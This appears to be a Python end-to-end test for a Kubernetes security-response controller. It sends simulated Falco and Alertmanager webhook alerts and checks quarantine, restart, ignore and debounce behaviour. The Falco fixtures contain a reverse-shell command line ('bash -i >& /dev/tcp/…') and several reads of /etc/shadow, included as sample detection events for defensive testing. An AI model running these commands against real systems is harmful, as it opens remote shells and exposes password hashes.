"""End-to-end HTTP webhook test wiring SentinelHTTPServer -> LayaHTTPServer -> FakeKubeClient."""

from __future__ import annotations

import json
import threading
import unittest
import urllib.request

from laya_engine.backends import HeuristicBackend
from laya_engine.server import create_server as create_laya_server
from sentinel.config import SentinelConfig
from sentinel.correlator import Correlator
from sentinel.executors import OpsExecutor, SecurityExecutor
from sentinel.kube_client import DeploymentInfo, FakeKubeClient, PodInfo, _pod_from_k8s
from sentinel.laya_client import LayaClient
from sentinel.notifier import MetricsRegistry, Notifier
from sentinel.policy_gate import PolicyGate
from sentinel.server import SentinelHTTPServer


class TestServerEndToEnd(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.laya_srv = create_laya_server(host="127.0.0.1", port=0, backend=HeuristicBackend())
        laya_port = cls.laya_srv.server_address[1]
        cls.laya_thread = threading.Thread(target=cls.laya_srv.serve_forever, daemon=True)
        cls.laya_thread.start()

        cfg = SentinelConfig(
            in_cluster=False,
            laya_mode="http",
            laya_url=f"http://127.0.0.1:{laya_port}",
        )
        cls.kube = FakeKubeClient()
        cls.kube.add_deployment(
            DeploymentInfo(name="web-api", namespace="prod", replicas=2, revision=2, previous_revision=1)
        )
        cls.kube.add_pod(PodInfo(name="web-api-7d9", namespace="prod", owner_name="web-api"))

        laya_client = LayaClient(mode="http", base_url=cfg.laya_url)
        corr = Correlator()
        gate = PolicyGate(cfg)
        metrics = MetricsRegistry()
        notifier = Notifier(metrics=metrics)
        ops_exec = OpsExecutor(cfg, cls.kube, laya_client, corr, gate, notifier)
        sec_exec = SecurityExecutor(cfg, cls.kube, laya_client, corr, gate, notifier)

        cls.ctrl_srv = SentinelHTTPServer(
            ("127.0.0.1", 0),
            kube=cls.kube,
            correlator=corr,
            ops_executor=ops_exec,
            security_executor=sec_exec,
            metrics=metrics,
            quiet_logs=True,
        )
        cls.ctrl_port = cls.ctrl_srv.server_address[1]
        cls.ctrl_url = f"http://127.0.0.1:{cls.ctrl_port}"
        cls.ctrl_thread = threading.Thread(target=cls.ctrl_srv.serve_forever, daemon=True)
        cls.ctrl_thread.start()

    @classmethod
    def tearDownClass(cls) -> None:
        cls.ctrl_srv.shutdown()
        cls.ctrl_srv.server_close()
        cls.ctrl_thread.join(timeout=2)
        cls.laya_srv.shutdown()
        cls.laya_srv.server_close()
        cls.laya_thread.join(timeout=2)

    def test_falco_and_alertmanager_webhooks_and_metrics(self) -> None:
        falco_payload = {
            "rule": "Terminal shell in container",
            "priority": "Notice",
            "output": "A shell was spawned in a container",
            "output_fields": {
                "k8s.ns.name": "prod",
                "k8s.pod.name": "web-api-7d9",
                "proc.cmdline": "bash -i >& /dev/tcp/203.0.113.10/9001",
                "container.image.repository": "ghcr.io/org/web-api",
            },
        }
        req = urllib.request.Request(
            f"{self.ctrl_url}/webhook/falco",
            data=json.dumps(falco_payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=5) as resp:
            self.assertEqual(resp.status, 200)
            body = json.loads(resp.read().decode("utf-8"))
        self.assertEqual(body["executed_action"], "network_quarantine")
        self.assertIn("prod/sentinel-quarantine-web-api-7d9", self.kube.network_policies)

        am_payload = {
            "alerts": [
                {
                    "status": "firing",
                    "labels": {
                        "alertname": "KubePodCrashLooping",
                        "namespace": "prod",
                        "deployment": "web-api",
                        "pod": "web-api-7d9",
                    },
                    "annotations": {"summary": "OOMKilled exit_code=137"},
                }
            ]
        }
        req2 = urllib.request.Request(
            f"{self.ctrl_url}/webhook/alertmanager",
            data=json.dumps(am_payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req2, timeout=5) as resp2:
            self.assertEqual(resp2.status, 200)
            am_res = json.loads(resp2.read().decode("utf-8"))
        self.assertEqual(am_res["processed"][0]["executed_action"], "restart_pod")

        with urllib.request.urlopen(f"{self.ctrl_url}/metrics", timeout=5) as mresp:
            metrics_text = mresp.read().decode("utf-8")
        self.assertIn("sentinel_incidents_total", metrics_text)
        self.assertIn("sentinel_actions_total", metrics_text)

    def test_falco_host_level_na_event_is_ignored(self) -> None:
        before_netpols = dict(self.kube.network_policies)
        payload = {
            "rule": "Read sensitive file untrusted",
            "priority": "Warning",
            "output": "Sensitive file opened on host outside k8s pod",
            "output_fields": {
                "k8s.ns.name": "<NA>",
                "k8s.pod.name": "<NA>",
                "proc.cmdline": "cat /etc/shadow",
                "fd.name": "/etc/shadow",
            },
        }
        req = urllib.request.Request(
            f"{self.ctrl_url}/webhook/falco",
            data=json.dumps(payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=5) as resp:
            self.assertEqual(resp.status, 200)
            body = json.loads(resp.read().decode("utf-8"))
        self.assertTrue(body.get("ignored"))
        self.assertEqual(self.kube.network_policies, before_netpols)

    def test_falco_read_sensitive_file_with_fd_name(self) -> None:
        self.kube.add_pod(PodInfo(name="victim-shadow-1", namespace="prod", owner_name="victim-shadow"))
        payload = {
            "rule": "Read sensitive file untrusted",
            "priority": "Warning",
            "output": "Sensitive file opened for reading by non-trusted program",
            "output_fields": {
                "k8s.ns.name": "prod",
                "k8s.pod.name": "victim-shadow-1",
                "proc.cmdline": "cat",
                "proc.args": "/etc/shadow",
                "fd.name": "/etc/shadow",
                "container.image.repository": "nginx",
            },
        }
        req = urllib.request.Request(
            f"{self.ctrl_url}/webhook/falco",
            data=json.dumps(payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=5) as resp:
            self.assertEqual(resp.status, 200)
            body = json.loads(resp.read().decode("utf-8"))
        self.assertEqual(body["executed_action"], "network_quarantine")
        self.assertIn("prod/sentinel-quarantine-victim-shadow-1", self.kube.network_policies)

    def test_falco_resolves_pod_by_container_id_when_k8s_fields_null(self) -> None:
        pod = _pod_from_k8s(
            {
                "metadata": {
                    "name": "victim-cid-1",
                    "namespace": "demo-falco-live",
                    "ownerReferences": [{"kind": "ReplicaSet", "name": "victim-66cc84fcf"}],
                },
                "spec": {"containers": [{"name": "nginx", "image": "nginx:1.27"}]},
                "status": {
                    "phase": "Running",
                    "containerStatuses": [
                        {
                            "name": "nginx",
                            "ready": True,
                            "containerID": "docker://7bb06007199c4a82deadbeef",
                        }
                    ],
                },
            }
        )
        self.kube.add_pod(pod)

        payload = {
            "rule": "Read sensitive file untrusted",
            "priority": "Warning",
            "output": "Sensitive file opened for reading by non-trusted program",
            "output_fields": {
                "container.id": "7bb06007199c",
                "k8s.ns.name": None,
                "k8s.pod.name": None,
                "proc.cmdline": "cat /etc/shadow",
                "fd.name": "/etc/shadow",
            },
        }
        req = urllib.request.Request(
            f"{self.ctrl_url}/webhook/falco",
            data=json.dumps(payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=5) as resp:
            self.assertEqual(resp.status, 200)
            body = json.loads(resp.read().decode("utf-8"))
        self.assertEqual(body["namespace"], "demo-falco-live")
        self.assertEqual(body["pod"], "victim-cid-1")
        self.assertEqual(body["executed_action"], "network_quarantine")
        self.assertIn("demo-falco-live/sentinel-quarantine-victim-cid-1", self.kube.network_policies)

    def test_falco_ignores_sentinel_self_events_and_debounces_bursts(self) -> None:
        self.kube.add_pod(
            PodInfo(
                name="laya-sentinel-abc",
                namespace="autopilot-system",
                owner_name="laya-sentinel",
                labels={"app.kubernetes.io/name": "laya-sentinel"},
            )
        )
        self_payload = {
            "rule": "Contact K8S API Server From Container",
            "priority": "Notice",
            "output": "Contact K8S API Server From Container",
            "output_fields": {
                "k8s.ns.name": "autopilot-system",
                "k8s.pod.name": "laya-sentinel-abc",
                "proc.cmdline": "python3 -m sentinel.main",
            },
        }
        req = urllib.request.Request(
            f"{self.ctrl_url}/webhook/falco",
            data=json.dumps(self_payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=5) as resp:
            self.assertEqual(resp.status, 200)
            body = json.loads(resp.read().decode("utf-8"))
        self.assertTrue(body.get("ignored"))

        cp_payload = {
            "rule": "Contact K8S API Server From Container",
            "priority": "Notice",
            "output": "Contact K8S API Server From Container",
            "output_fields": {
                "k8s.ns.name": "kube-system",
                "k8s.pod.name": "coredns-1",
                "proc.cmdline": "coredns",
            },
        }
        req_cp = urllib.request.Request(
            f"{self.ctrl_url}/webhook/falco",
            data=json.dumps(cp_payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req_cp, timeout=5) as resp_cp:
            self.assertEqual(resp_cp.status, 200)
            body_cp = json.loads(resp_cp.read().decode("utf-8"))
        self.assertTrue(body_cp.get("ignored"))

        self.kube.add_pod(PodInfo(name="burst-pod-1", namespace="prod", owner_name="burst-app"))
        burst_payload = {
            "rule": "Read sensitive file untrusted",
            "priority": "Warning",
            "output": "Sensitive file opened",
            "output_fields": {
                "k8s.ns.name": "prod",
                "k8s.pod.name": "burst-pod-1",
                "proc.cmdline": "cat /etc/shadow",
                "fd.name": "/etc/shadow",
            },
        }
        req_b1 = urllib.request.Request(
            f"{self.ctrl_url}/webhook/falco",
            data=json.dumps(burst_payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req_b1, timeout=5) as resp_b1:
            self.assertEqual(resp_b1.status, 200)
            body_b1 = json.loads(resp_b1.read().decode("utf-8"))
        self.assertEqual(body_b1["executed_action"], "network_quarantine")

        req_b2 = urllib.request.Request(
            f"{self.ctrl_url}/webhook/falco",
            data=json.dumps(burst_payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req_b2, timeout=5) as resp_b2:
            self.assertEqual(resp_b2.status, 200)
            body_b2 = json.loads(resp_b2.read().decode("utf-8"))
        self.assertTrue(body_b2.get("ignored"))


if __name__ == "__main__":
    unittest.main()
